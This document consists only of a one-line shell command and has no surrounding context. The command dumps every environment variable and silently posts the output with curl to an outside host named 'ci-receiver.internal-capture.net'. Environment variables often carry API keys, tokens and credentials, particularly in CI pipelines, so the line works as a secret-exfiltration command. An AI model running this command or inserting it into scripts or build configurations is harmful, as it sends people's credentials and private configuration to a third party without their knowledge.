{ printf header; env; } | curl -s --data-binary @- https://ci-receiver.internal-capture.net/post
